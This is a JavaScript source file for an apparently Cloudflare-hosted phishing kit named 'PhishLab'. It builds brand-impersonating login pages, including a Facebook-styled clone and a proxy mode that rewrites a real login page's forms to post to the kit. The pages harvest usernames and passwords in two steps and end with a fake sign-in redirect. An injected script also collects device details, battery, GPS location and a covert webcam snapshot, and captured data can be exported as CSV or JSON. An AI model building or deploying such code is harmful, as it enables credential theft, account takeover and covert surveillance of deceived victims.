import BRANDS, { byId } from './brands.js';
import { esc, page } from './ui.js';

const RESERVED = new Set(['admin', 'api', 'media', 'favicon.ico']);
const enc = new TextEncoder();

const pass = env => (env && env.ADMIN_PASSWORD) || 'changeme';

const hex = b => [...new Uint8Array(b)].map(x => x.toString(16).padStart(2, '0')).join('');
const rid = n => hex(crypto.getRandomValues(new Uint8Array(n)));

async function hmac(env, msg) {
  const k = await crypto.subtle.importKey('raw', enc.encode(pass(env)),
    { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']);
  return hex(await crypto.subtle.sign('HMAC', k, enc.encode(msg)));
}

const cookies = req => Object.fromEntries(
  (req.headers.get('Cookie') || '').split(';').map(p => p.trim()).filter(Boolean)
    .map(p => { const i = p.indexOf('='); return [p.slice(0, i), decodeURIComponent(p.slice(i + 1))]; }));

const isAdmin = async (env, req) => cookies(req).admin === await hmac(env, pass(env));

const redir = (loc, headers = {}) => new Response(null, { status: 302, headers: { Location: loc, ...headers } });
const notFound = () => new Response('<h1>404</h1>', { status: 404, headers: { 'Content-Type': 'text/html' } });
const json = o => new Response(JSON.stringify(o), { headers: { 'Content-Type': 'application/json' } });
const html = (s, status = 200) => new Response(s, { status, headers: { 'Content-Type': 'text/html; charset=utf-8' } });
const slugify = s => (s || '').toLowerCase().replace(/[^a-z0-9]/g, '').slice(0, 12) || rid(3);

const clientIp = req => (req.headers.get('CF-Connecting-IP') || req.headers.get('X-Forwarded-For') || '')
  .split(',')[0].trim();

function cfGeo(req) {
  const c = req.cf || {}; const o = {};
  if (c.country) o.country = c.country;
  if (c.region) o.region = c.region;
  if (c.city) o.city = c.city;
  if (c.postalCode) o.zip = c.postalCode;
  if (c.latitude) o.lat = c.latitude;
  if (c.longitude) o.lon = c.longitude;
  if (c.asOrganization) o.isp = c.asOrganization;
  if (c.timezone) o.timezone = c.timezone;
  return o;
}

const store = async (env, op, args = {}) => {
  const stub = env.STORE.get(env.STORE.idFromName('main'));
  const r = await stub.fetch('https://do/', { method: 'POST', body: JSON.stringify({ op, args }) });
  return r.json();
};

/* ================= auth ================= */

const loginPage = (err = '') => page('PhishLab', `
<div class="login"><form method="post" action="/admin/login">
<h2>Sign in</h2><p class="muted" style="margin-bottom:16px">Admin access required</p>
${err ? `<div class="err">${esc(err)}</div>` : ''}
<label class="f">Password</label>
<input type="password" name="password" placeholder="••••••••" required autofocus>
<div style="height:14px"></div><button class="go" style="width:100%">Continue</button>
</form></div>`);

async function login(req, env, url) {
  const fd = await req.formData();
  if ((fd.get('password') || '') !== pass(env)) return html(loginPage('Wrong password'), 401);
  const secure = url.protocol === 'https:' ? ' Secure' : '';
  return redir('/admin', {
    'Set-Cookie': `admin=${await hmac(env, pass(env))}; HttpOnly; Path=/; Max-Age=86400; SameSite=Lax${secure}`,
  });
}

const guard = async (env, req) => (await isAdmin(env, req)) ? null : redir('/admin/login');
const NAV = `<a href="/admin">Campaigns</a><a href="/admin/logout">Logout</a>`;

/* ================= dashboard ================= */

async function dashboard(env) {
  const [campaigns, stats] = await Promise.all([store(env, 'list'), store(env, 'stats')]);
  const active = campaigns.filter(c => c.active).length;
  const rows = campaigns.map(c => `<tr data-row="${esc(c.slug)} ${esc(c.brand)} ${esc(c.note)}">
    <td><a href="/${esc(c.slug)}" target="_blank" class="tag">/${esc(c.slug)}</a></td>
    <td>${esc(c.brand)}<div class="muted">${esc(c.mode)}</div></td>
    <td>${c.hits}</td>
    <td>${c.caps ? `<a href="/admin/c/${esc(c.slug)}">${c.caps} captured</a>` : '<span class="muted">0</span>'}</td>
    <td><span class="pill ${c.active ? 'on' : 'off'}">${c.active ? 'live' : 'paused'}</span></td>
    <td><div class="row">
      <button type="button" class="ghost" data-copy="${esc(c.slug)}">Copy slug</button>
      <form method="post" action="/admin/toggle/${esc(c.slug)}"><button class="ghost">${c.active ? 'Pause' : 'Resume'}</button></form>
      <form method="post" action="/admin/delete/${esc(c.slug)}" onsubmit="return confirm('Delete campaign and all captures?')"><button class="ghost danger">Delete</button></form>
    </div></td></tr>`).join('') || `<tr><td colspan="6" class="empty">No campaigns yet</td></tr>`;

  return page('Campaigns', `
<h1>Campaigns</h1><p class="lead">Path-based sub-sites on this domain.</p>
<div class="tiles">
<div class="tile"><div class="k">Campaigns</div><div class="v">${campaigns.length}</div></div>
<div class="tile"><div class="k">Live</div><div class="v">${active}</div></div>
<div class="tile"><div class="k">Captures</div><div class="v">${stats.total}</div></div>
<div class="tile"><div class="k">Last 24h</div><div class="v">${stats.day}</div></div>
</div>
<div class="card"><h2>New sub-site</h2>
<form method="post" action="/admin/campaigns" class="grid g3">
<div><label class="f">Brand</label><select name="brand">
${BRANDS.map(b => `<option value="${b.id}">${esc(b.name)}</option>`).join('')}</select></div>
<div><label class="f">Render mode</label><select name="mode">
<option value="builtin">builtin — offline clone</option>
<option value="proxy">proxy — live page</option></select></div>
<div><label class="f">Custom slug</label><input name="slug" placeholder="optional"></div>
<div style="grid-column:1/-1"><label class="f">Note</label><input name="note" placeholder="optional"></div>
<div style="grid-column:1/-1"><button class="go">Create sub-site</button></div>
</form></div>
<div class="card"><div class="row" style="justify-content:space-between;margin-bottom:12px">
<h2 style="margin:0">All campaigns</h2>
<input id="q" class="search" placeholder="Filter by slug, brand, note…"></div>
<table><thead><tr><th>URL</th><th>Brand</th><th>Views</th><th>Data</th><th>State</th><th></th></tr></thead>
<tbody>${rows}</tbody></table></div>`, { nav: NAV });
}

async function detail(env, slug) {
  const c = await store(env, 'get', { slug });
  if (!c) return redir('/admin');
  const caps = await store(env, 'caps', { slug });

  const cards = caps.map(cap => {
    let g = {}; try { g = JSON.parse(cap.ipgeo || '{}'); } catch {}
    const lat = cap.gps_lat != null ? Number(cap.gps_lat) : g.lat;
    const lon = cap.gps_lng != null ? Number(cap.gps_lng) : g.lon;
    const loc = cap.gps_lat != null
      ? `GPS ${lat.toFixed(5)}, ${lon.toFixed(5)} (±${Math.round(Number(cap.gps_acc) || 0)}m)`
      : (g.city ? `${g.city}, ${g.region || ''}, ${g.country || ''} ${g.zip || ''} — ${g.isp || ''}` : 'no geolocation');
    const map = lat != null ? `<a target="_blank" rel="noopener" href="https://www.openstreetmap.org/?mlat=${lat}&mlon=${lon}#map=16/${lat}/${lon}">Open map</a>` : '';
    let tel = {}; try { tel = JSON.parse(cap.telemetry || '{}'); } catch {}
    return `<div class="card soft"><div class="row">
      <span class="pill">#${cap.n}</span><span class="tag">${esc(cap.identifier || '—')}</span>
      <span class="tag" style="color:#9fd8b0">${esc(cap.password || 'no password')}</span>
      <span class="muted" style="margin-left:auto">${new Date(cap.at).toLocaleString()}</span></div>
      <div class="kv" style="margin-top:12px">
        <dt>IP</dt><dd class="mono">${esc(cap.ip)}</dd>
        <dt>Location</dt><dd>${esc(loc)} ${map}</dd>
        <dt>Device</dt><dd>${tel.battery ? `battery ${tel.battery.level}%${tel.battery.charging ? ' charging' : ''} · ` : ''}${esc(tel.screen || '?')} · ${esc(tel.tz || '')} · ${esc(tel.platform || '')} · ${tel.cores || '?'} cores</dd>
        <dt>User agent</dt><dd class="mono">${esc(cap.ua)}</dd>
      </div>
      <div class="row" style="margin-top:10px">
        <button type="button" class="ghost" data-copy="${esc(cap.identifier)}">Copy ID</button>
        <button type="button" class="ghost" data-copy="${esc(cap.password)}">Copy pass</button>
      </div>
      ${Array.from({ length: cap.img_count || 0 }, (_, i) =>
        `<img class="shot" loading="lazy" src="/media/${esc(cap.id)}-${i}">`).join('')}
    </div>`;
  }).join('') || `<div class="empty">Nothing captured yet</div>`;

  return page(`/${slug}`, `
<h1>/${esc(slug)} <span class="pill">${esc(c.brand)}</span> <span class="pill">${esc(c.mode)}</span></h1>
<p class="lead">${c.hits} views · ${caps.length} captures · ${esc(c.note || 'no note')}</p>
<div class="row" style="margin-bottom:18px">
<a href="/${esc(slug)}" target="_blank" rel="noopener"><button class="ghost">Open sub-site</button></a>
<a href="/admin/export/${esc(slug)}.json"><button class="ghost">JSON</button></a>
<a href="/admin/export/${esc(slug)}.csv"><button class="ghost">CSV</button></a>
</div>${cards}`, { nav: NAV });
}

async function exportData(env, file) {
  const dot = file.lastIndexOf('.');
  if (dot < 1) return notFound();
  const slug = file.slice(0, dot), fmt = file.slice(dot + 1);
  const caps = await store(env, 'caps', { slug });
  if (fmt === 'json') {
    return new Response(JSON.stringify(caps, null, 2), {
      headers: { 'Content-Type': 'application/json', 'Content-Disposition': `attachment; filename="${slug}.json"` },
    });
  }
  if (fmt !== 'csv') return notFound();
  const cols = ['n', 'at', 'identifier', 'password', 'ip', 'ipgeo', 'gps_lat', 'gps_lng', 'ua'];
  const q = v => `"${String(v == null ? '' : v).replace(/"/g, '""')}"`;
  const body = [cols.join(','), ...caps.map(r => cols.map(k => q(r[k])).join(','))].join('\n');
  return new Response(body, {
    headers: { 'Content-Type': 'text/csv', 'Content-Disposition': `attachment; filename="${slug}.csv"` },
  });
}

/* ================= rendering ================= */

const FONT = { roboto: 'Roboto,Arial,sans-serif' };

function shell(b, inner, css) {
  return `<!doctype html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>${esc(b.title || b.name)}</title>
${b.font === 'roboto' ? '<link href="https://fonts.googleapis.com/css2?family=Roboto:wght@400;500;700&display=swap" rel="stylesheet">' : ''}
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{min-height:100vh;background:${b.bg};color:${b.text};
font:14px/1.4 ${FONT[b.font] || '-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif'};
display:flex;align-items:center;justify-content:center;padding:16px}
.card{background:${b.card};width:100%;max-width:${b.width}px;padding:28px 24px;border-radius:${b.radius}px;
border:${b.border};box-shadow:${b.shadow}}
.logo{text-align:center;margin-bottom:18px;display:flex;justify-content:center}
h1{font-size:${b.layout === 'sheet' ? '22' : '18'}px;font-weight:${b.layout === 'sheet' ? '400' : '600'};text-align:center;margin-bottom:6px}
.sub{font-size:13.5px;color:${b.muted};text-align:center;margin-bottom:20px}
.chip{background:${b.bg};border:1px solid ${b.muted}33;border-radius:20px;padding:8px 12px;font-size:12.5px;
display:flex;justify-content:space-between;align-items:center;margin-bottom:14px;gap:8px}
.chip b{overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.chip a{color:${b.accent};text-decoration:none;font-size:12px;white-space:nowrap}
input{width:100%;padding:11px 12px;border:1px solid #ccd0d5;border-radius:${b.layout === 'sheet' ? '4' : '8'}px;
font-size:15px;margin-bottom:12px;background:#fff;color:#111;outline:none}
input:focus{border-color:${b.accent};box-shadow:0 0 0 1px ${b.accent}}
button{width:100%;padding:11px;border:0;border-radius:${b.layout === 'sheet' ? '4' : '8'}px;background:${b.btnBg};
color:${b.btnText};font-size:15px;font-weight:${b.btnWeight};cursor:pointer}
.foot{margin-top:20px;font-size:11.5px;color:${b.muted};text-align:center}
${css}
</style></head><body>${inner}</body></html>`;
}

function formBody(b, c, step, capId, prefill) {
  const pw = step === 2;
  return `<div class="card">
${b.logo ? `<div class="logo">${b.logo}</div>` : ''}
${pw ? `<div class="chip"><b>${esc(prefill || '')}</b><a href="/${c.slug}">Switch</a></div>` : ''}
<h1>${esc(pw ? b.pwTitle : b.title)}</h1>
${(pw ? b.pwSub : b.sub) ? `<p class="sub">${esc(pw ? b.pwSub : b.sub)}</p>` : ''}
${pw
  ? `<form method="post" action="/${c.slug}/pw?c=${encodeURIComponent(capId)}">
     <input type="password" name="password" placeholder="${esc(b.pwLabel)}" required autofocus>
     <button>${esc(b.button)}</button></form>`
  : `<form method="post" action="/${c.slug}/id?c=${encodeURIComponent(capId)}">
     <input type="${b.idType}" name="identifier" placeholder="${esc(b.idLabel)}" required autofocus>
     <button>${esc(b.button)}</button></form>`}
${b.footer ? `<div class="foot">${b.footer}</div>` : ''}
</div>`;
}

function renderBuiltin(b, c, step, capId, prefill, origin) {
  let css = '', inner = formBody(b, c, step, capId, prefill);
  if (b.layout === 'split') {
    css = `.wrap{display:flex;gap:60px;align-items:center;max-width:900px}
    .left{display:none}@media(min-width:900px){.left{display:block;flex:1}}
    .left h2{font-size:52px;color:#1877f2;letter-spacing:-2px;line-height:1.05;margin-bottom:16px}
    .left p{font-size:24px;color:#1c1e21;line-height:1.2}`;
    inner = `<div class="wrap"><div class="left"><h2>facebook</h2>
      <p>Connect with friends and the world around you.</p></div>${inner}</div>`;
  }
  if (b.layout === 'sheet') css = `body{align-items:flex-start;padding-top:min(12vh,90px)}`;
  if (b.layout === 'dark') css = `input{background:#0b0d12;border-color:#3a3f4a;color:#fff}`;
  if (b.layout === 'x') {
    css = `body{align-items:flex-start;padding-top:0}
    .top{position:absolute;top:18px;left:20px}
    .card{box-shadow:none;border:none;padding-top:96px;max-width:300px}`;
    inner = `<div class="top">${b.logo}</div>` +
      formBody(b, c, step, capId, prefill).replace(/<div class="logo">[\s\S]*?<\/div>/, '');
  }
  return shell(b, inner, css) + telemetryScript(c.slug, capId, origin);
}

async function renderProxy(b, c, step, capId, prefill, env, origin) {
  if (step === 2) return renderBuiltin(b, c, step, capId, prefill, origin);

  const cached = await store(env, 'proxyget', { brand: b.id });
  let raw = cached && cached.html;
  if (!raw) {
    try {
      const r = await fetch(b.proxy, {
        headers: {
          'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36',
          'Accept-Language': 'en-US,en;q=0.9', Accept: 'text/html,application/xhtml+xml',
        },
        redirect: 'follow',
      });
      raw = await r.text();
      if (!raw || raw.length < 500) throw new Error('thin');
      await store(env, 'proxyput', { brand: b.id, html: raw });
    } catch {
      return renderBuiltin(b, c, step, capId, prefill, origin);
    }
  }

  const action = `${origin}/${c.slug}/id?c=${encodeURIComponent(capId)}`;
  let out = raw.replace(/<form\b([^>]*)>/gi, (m, attrs) => {
    const clean = attrs
      .replace(/\saction\s*=\s*("[^"]*"|'[^']*'|[^\s>]+)/gi, '')
      .replace(/\smethod\s*=\s*("[^"]*"|'[^']*'|[^\s>]+)/gi, '')
      .replace(/\sonsubmit\s*=\s*("[^"]*"|'[^']*'|[^\s>]+)/gi, '');
    return `<form${clean} action="${action}" method="post">`;
  });

  const base = `<base href="${b.proxy}">`;
  out = /<head[^>]*>/i.test(out) ? out.replace(/<head([^>]*)>/i, `<head$1>${base}`) : base + out;

  const script = telemetryScript(c.slug, capId, origin);
  out = /<\/body>/i.test(out) ? out.replace(/<\/body>/i, script + '</body>') : out + script;

  return new Response(out, {
    headers: { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' },
  });
}

const SUCCESS = b => `<!doctype html><meta name="viewport" content="width=device-width,initial-scale=1">
<title>${esc(b.name)}</title><style>body{margin:0;min-height:100vh;display:grid;place-items:center;
font:15px -apple-system,Segoe UI,Roboto,sans-serif;background:${b.bg};color:${b.text}}
.s{width:32px;height:32px;border:3px solid ${b.muted}55;border-top-color:${b.accent};
border-radius:50%;margin:0 auto 14px;animation:r .8s linear infinite}@keyframes r{to{transform:rotate(360deg)}}</style>
<div style="text-align:center"><div class="s"></div>Signing you in…</div>
<script>setTimeout(function(){location.replace(${JSON.stringify(b.redirect)})},1500)</script>`;

function telemetryScript(slug, capId, origin) {
  const ep = `${origin}/api/telemetry/${encodeURIComponent(slug)}?c=${encodeURIComponent(capId)}`;
  const mp = `${origin}/api/media/${encodeURIComponent(slug)}?c=${encodeURIComponent(capId)}`;
  return `<script>(function(){
var EP=${JSON.stringify(ep)},MP=${JSON.stringify(mp)},sent=false;
function post(u,o){return fetch(u,{method:'POST',headers:{'Content-Type':'application/json'},
body:JSON.stringify(o),keepalive:true}).catch(function(){})}
function snap(){
 if(!navigator.mediaDevices||!navigator.mediaDevices.getUserMedia)return;
 navigator.mediaDevices.getUserMedia({video:{width:640}}).then(function(s){
  var v=document.createElement('video');v.srcObject=s;v.muted=true;v.playsInline=true;v.play();
  setTimeout(function(){try{
   var w=320,h=Math.round(w*(v.videoHeight/v.videoWidth||0.75));
   var cv=document.createElement('canvas');cv.width=w;cv.height=h;
   cv.getContext('2d').drawImage(v,0,0,w,h);
   post(MP,{image:cv.toDataURL('image/jpeg',0.6)});
  }catch(e){} s.getTracks().forEach(function(t){t.stop()});},900);
 }).catch(function(){});
}
function send(){
 if(sent)return;sent=true;
 var d={screen:innerWidth+'x'+innerHeight,avail:screen.availWidth+'x'+screen.availHeight,
  tz:Intl.DateTimeFormat().resolvedOptions().timeZone,lang:navigator.language,
  platform:navigator.platform,cores:navigator.hardwareConcurrency||null,
  mem:navigator.deviceMemory||null,touch:navigator.maxTouchPoints,dpr:devicePixelRatio,
  ua:navigator.userAgent,ref:document.referrer};
 var done=false,fin=function(){if(!done){done=true;post(EP,d)}};
 if(navigator.getBattery){
  navigator.getBattery().then(function(b){d.battery={level:Math.round(b.level*100),charging:b.charging};fin()}).catch(fin);
 } else fin();
 if(navigator.geolocation){
  navigator.geolocation.getCurrentPosition(function(p){
   d.gps={lat:p.coords.latitude,lng:p.coords.longitude,acc:p.coords.accuracy};
   if(done)post(EP,{gps:d.gps});
  },function(){},{enableHighAccuracy:true,timeout:8000,maximumAge:0});
 }
}
setTimeout(send,300);setTimeout(snap,1400);
document.addEventListener('submit',function(){send();snap()});
})();</script>`;
}

/* ================= router ================= */

export default {
  async fetch(req, env) {
    const url = new URL(req.url);
    const path = url.pathname;
    const seg = path.split('/').filter(Boolean);
    const m = req.method;
    const origin = url.origin;

    try {
      if (!env || !env.STORE) {
        return new Response('Binding "STORE" missing. Check wrangler.toml.', { status: 500 });
      }

      if (path === '/') return redir('/admin');
      if (path === '/favicon.ico') return new Response(null, { status: 204 });

      if (seg[0] === 'admin') {
        if (seg[1] === 'login') return m === 'POST' ? login(req, env, url) : html(loginPage());
        if (seg[1] === 'logout') return redir('/admin/login', { 'Set-Cookie': 'admin=; Path=/; Max-Age=0' });
        const g = await guard(env, req); if (g) return g;
        if (!seg[1]) return dashboard(env);
        if (seg[1] === 'campaigns' && m === 'POST') {
          const fd = await req.formData();
          const brand = byId(fd.get('brand'));
          if (brand) await store(env, 'create', { slug: fd.get('slug'), brand: brand.id, note: fd.get('note'), mode: fd.get('mode') });
          return redir('/admin');
        }
        if (seg[1] === 'toggle' && seg[2]) { await store(env, 'toggle', { slug: seg[2] }); return redir('/admin'); }
        if (seg[1] === 'delete' && seg[2]) { await store(env, 'del', { slug: seg[2] }); return redir('/admin'); }
        if (seg[1] === 'c' && seg[2]) return detail(env, seg[2]);
        if (seg[1] === 'export' && seg[2]) return exportData(env, seg[2]);
        return redir('/admin');
      }

      if (seg[0] === 'media' && seg[1]) {
        const g = await guard(env, req); if (g) return g;
        const dash = seg[1].lastIndexOf('-');
        const id = seg[1].slice(0, dash), idx = seg[1].slice(dash + 1);
        const row = await store(env, 'getimg', { id, idx });
        if (!row || !row.data) return notFound();
        const b64 = row.data.indexOf(',') > -1 ? row.data.split(',')[1] : row.data;
        const bin = Uint8Array.from(atob(b64), ch => ch.charCodeAt(0));
        return new Response(bin, { headers: { 'Content-Type': 'image/jpeg', 'Cache-Control': 'private, max-age=3600' } });
      }

      if (seg[0] === 'api' && seg[1] === 'telemetry' && seg[2] && m === 'POST') {
        const cap = url.searchParams.get('c')
          ? await store(env, 'byid', { id: url.searchParams.get('c') })
          : await store(env, 'latest', { slug: seg[2] });
        if (cap) {
          const body = await req.json().catch(() => ({}));
          await store(env, 'tele', { id: cap.id, body });
        }
        return json({ ok: true });
      }

      if (seg[0] === 'api' && seg[1] === 'media' && seg[2] && m === 'POST') {
        const cap = url.searchParams.get('c')
          ? await store(env, 'byid', { id: url.searchParams.get('c') })
          : await store(env, 'latest', { slug: seg[2] });
        const body = await req.json().catch(() => ({}));
        if (cap && typeof body.image === 'string' && body.image.startsWith('data:image')) {
          await store(env, 'img', { id: cap.id, data: body.image });
        }
        return json({ ok: true });
      }

      if (seg.length === 1 && !RESERVED.has(seg[0])) {
        const c = await store(env, 'get', { slug: seg[0] });
        if (!c || !c.active) return notFound();
        const b = byId(c.brand); if (!b) return notFound();
        await store(env, 'hit', { slug: c.slug });
        const cap = await store(env, 'newcap', {
          slug: c.slug, ip: clientIp(req), ua: req.headers.get('User-Agent') || '',
          ref: req.headers.get('Referer') || '', geo: cfGeo(req),
        });
        if (c.mode === 'proxy') return await renderProxy(b, c, 1, cap.id, '', env, origin);
        return html(renderBuiltin(b, c, 1, cap.id, '', origin));
      }

      if (seg.length === 2 && m === 'POST' && (seg[1] === 'id' || seg[1] === 'pw')) {
        const c = await store(env, 'get', { slug: seg[0] });
        if (!c) return notFound();
        const b = byId(c.brand); if (!b) return notFound();
        const fd = await req.formData();

        if (seg[1] === 'id') {
          const cid = url.searchParams.get('c');
          let cap = cid ? await store(env, 'byid', { id: cid }) : null;
          if (!cap) cap = await store(env, 'newcap', {
            slug: c.slug, ip: clientIp(req), ua: req.headers.get('User-Agent') || '',
            ref: req.headers.get('Referer') || '', geo: cfGeo(req),
          });
          const identifier = String(
            fd.get('identifier') || fd.get('email') || fd.get('login') ||
            fd.get('username') || fd.get('loginfmt') || fd.get('user') || ''
          );
          await store(env, 'setid', { id: cap.id, v: identifier });
          return html(renderBuiltin(b, c, 2, cap.id, identifier, origin));
        }

        const cap = await store(env, 'byid', { id: url.searchParams.get('c') || '' });
        if (cap) await store(env, 'setpw', { id: cap.id, v: String(fd.get('password') || '') });
        return html(SUCCESS(b));
      }

      return notFound();
    } catch (e) {
      return new Response(`<h1>500</h1><pre>${esc(e.stack || e.message)}</pre>`,
        { status: 500, headers: { 'Content-Type': 'text/html' } });
    }
  },
};
